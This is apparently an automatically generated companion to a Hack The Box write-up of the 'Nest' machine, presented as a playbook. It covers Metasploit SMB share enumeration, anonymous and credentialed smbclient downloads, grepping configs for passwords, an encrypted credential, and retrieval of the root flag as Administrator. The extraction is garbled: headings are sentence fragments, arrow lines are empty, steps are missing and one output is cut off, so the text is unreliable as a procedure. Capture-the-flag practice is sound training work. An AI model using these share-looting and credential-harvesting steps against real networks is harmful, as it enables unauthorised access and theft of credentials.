# Nest - Write-up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EBAEB35627ADBCFF`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Nest/nest-HTB-WU-noraj.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Nest/nest-HTB-WU-noraj.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

Public write-up for Nest - Write-up.

## Concept

Reproduce the documented solution for Nest - Write-up and recover the flag.

## Objective

Reproduce the documented solution for Nest - Write-up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- BlackArch
- share we can find some interesting files:
- able to see earlier:
- One of the file we retrieved is containing a password:

## Tools

nmap, strings, file, smbclient, crackmapexec

## Phases

### analysis: BlackArch

→ ,

**Expected:** msf5 auxiliary(scanner/smb/smb_enumshares) > run
...
[+] {target_ip}:445
- ADMIN$ - (DISK) Remote Admin
[+] {target_ip}:445
- C$ - (DISK) Default share
[+] {target_ip}:445
- Data - (DISK)
[+] {target_ip}:445
- IPC$ - (IPC) Remote IPC
[+] {target_ip}:445
- Secure$ - (DISK)
[+] {target_ip}:445
- Users - (DISK)
[*] {target_ip}:
- Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
...
msf5 auxiliary(scanner/smb/smb2) > run
...
[+] {target_ip}:445
- {target_ip} supports SMB 2 [dialect 255.2] and has been online
for 1 hours
...
[*] {target_ip}:445
- Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed

### analysis: share we can find some interesting files:

, → , →

**Expected:** $ smbclient -N \\\\{target_ip}\\Data
Unable to initialize messaging context
Try "help" to get a list of possible commands.
smb: \> recurse on
smb: \> prompt off
smb: \> mget *
NT_STATUS_ACCESS_DENIED listing \IT\*
NT_STATUS_ACCESS_DENIED listing \Production\*
NT_STATUS_ACCESS_DENIED listing \Reports\*
getting file \Shared\Maintenance\Maintenance Alerts.txt of size 48 as Maintenance Alerts.txt
(0,4 KiloBytes/sec) (average 0,4 KiloBytes/sec)
...
getting file \Shared\Templates\HR\Welcome Email.txt of size 425 as Welcome Email.txt (0,5
KiloBytes/sec) (average 0,5 KiloBytes/sec)

### analysis: able to see earlier:

, → , → , → , → , → , → , → → , → ,

**Expected:** $ smbclient \\\\{target_ip}\\Data -U TempUser
Unable to initialize messaging context
Enter WORKGROUP\TempUser's password:
Try "help" to get a list of possible commands.
smb: \> recurse on
smb: \> prompt off
smb: \> mget *
getting file \IT\Configs\Adobe\editing.xml of size 246 as editing.xml (1,9 KiloBytes/sec)
(average 1,9 KiloBytes/sec)
...
getting file \IT\Configs\Adobe\Options.txt of size 0 as Options.txt (0,0 KiloBytes/sec)
(average 1,1 KiloBytes/sec)
...
getting file \IT\Configs\Adobe\projects.xml of size 258 as projects.xml (0,4 KiloBytes/sec)
(average 0,6 KiloBytes/sec)
...
getting file \IT\Configs\Adobe\settings.xml of size 1274 as settings.xml (10,0 KiloBytes/sec)
(average 1,8 KiloBytes/sec)
...
getting file \IT\Configs\Atlas\Temp.XML of size 1369 as Temp.XML (4,1 KiloBytes/sec) (average
2,4 KiloBytes/sec)
...
getting file \IT\Configs\Microsoft\Options.xml of size 4598 as Options.xml (36,2
KiloBytes/sec) (average 5,3 KiloBytes/sec)
...
getting file \IT\Configs\NotepadPlusPlus\config.xml of size 6451 as config.xml (50,4
KiloBytes/sec) (average 8,9 KiloBytes/sec)
...
getting file \IT\Configs\NotepadPlusPlus\shortcuts.xml of size 2108 as shortcuts.xml (16,6
KiloBytes/sec) (a

### analysis: One of the file we retrieved is containing a password:

→ , → ,

**Expected:** $ grep -ri pass smb
smb/IT/Configs/RU Scanner/RU_config.xml:
fTEzAfYDoz1YzkqhQkH6GQFYKp1XY5hm7bjOP86yYxE=
...
smb/Shared/Templates/HR/Welcome Email.txt:Password: <REDACTED_SECRET>
...
$ cat 'smb/IT/Configs/RU Scanner/RU_config.xml'

...
389
c.smith
fTEzAfYDoz1YzkqhQkH6GQFYKp1XY5hm7bjOP86yYxE=

### analysis: 2020-08-06

, → , → , → , →

**Expected:** $ smbclient \\\\{target_ip}\\Users -U 'c.smith'
smb: \> recurse on
smb: \> prompt off
smb: \> mget *
NT_STATUS_ACCESS_DENIED listing \Administrator\*
getting file \C.Smith\HQK Reporting\AD Integration Module\HqkLdap.exe of size 17408 as
HqkLdap.exe (42,7 KiloBytes/sec) (average 42,7 KiloBytes/sec)
...
getting file \C.Smith\HQK Reporting\Debug Mode Password.txt of size 0 as Debug Mode
Password.txt (0,0 KiloBytes/sec) (average 34,7 KiloBytes/sec)
...
getting file \C.Smith\HQK Reporting\HQK_Config_Backup.xml of size 249 as HQK_Config_Backup.xml
(1,9 KiloBytes/sec) (average 27,8 KiloBytes/sec)
...
getting file \C.Smith\user.txt of size 32 as user.txt (0,3 KiloBytes/sec) (average 23,2
KiloBytes/sec)
...
NT_STATUS_ACCESS_DENIED listing \L.Frost\*
NT_STATUS_ACCESS_DENIED listing \R.Thompson\*
NT_STATUS_ACCESS_DENIED listing \TempUser\*

### analysis: .

→ ,

**Expected:** $ cat C.Smith/HQK\ Reporting/HQK_Config_Backup.xml

...
4386
C:\Program Files\HQK\ALL QUERIES

### analysis: We have 3 new commands now, but let’s start we the other commands we already had.

→ ,

**Expected:** >LIST
...
Use the query ID numbers below with the RUNQUERY command and the directory names with the
SETDIR command
...
QUERY FILES IN CURRENT DIRECTORY
...
[DIR] COMPARISONS
[1]
Invoices (Ordered By Customer)
[2]
Products Sold (Ordered By Customer)
[3]
Products Sold In Last 30 Days
...
Current Directory: ALL QUERIES

### analysis: directory in it. Let’s see this one:

, →

**Expected:** >setdir LDAP
...
Current directory set to LDAP
>list
...
Use the query ID numbers below with the RUNQUERY command and the directory names with the
SETDIR command
...
QUERY FILES IN CURRENT DIRECTORY
...
[1]
HqkLdap.exe
[2]
Ldap.conf
...
Current Directory: LDAP

### analysis: account:

→ ,

**Expected:** $ smbclient '\\{target_ip}\C$' -U 'Administrator'
Unable to initialize messaging context
Enter WORKGROUP\Administrator's password:
Try "help" to get a list of possible commands.
smb: \> cd Users\Administrator\Desktop
smb: \Users\Administrator\Desktop\> ls
.
DR
0 Sun Jan 26 08:20:50 2020
..
DR
0 Sun Jan 26 08:20:50 2020
desktop.ini
AHS
282 Sat Jan 25 23:02:44 2020
root.txt
A
32 Tue Aug 6 00:27:26 2019
...
10485247 blocks of size 4096. 6545277 blocks available
smb: \Users\Administrator\Desktop\> mget root.txt
Get file root.txt? y
getting file \Users\Administrator\Desktop\root.txt of size 32 as root.txt (0,3 KiloBytes/sec)
(average 0,3 KiloBytes/sec)
...
$ cat root.txt
6594c2eb084bc0f08a42f0b94b878c41

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Nest/nest-HTB-WU-noraj.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Nest/nest-HTB-WU-noraj.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
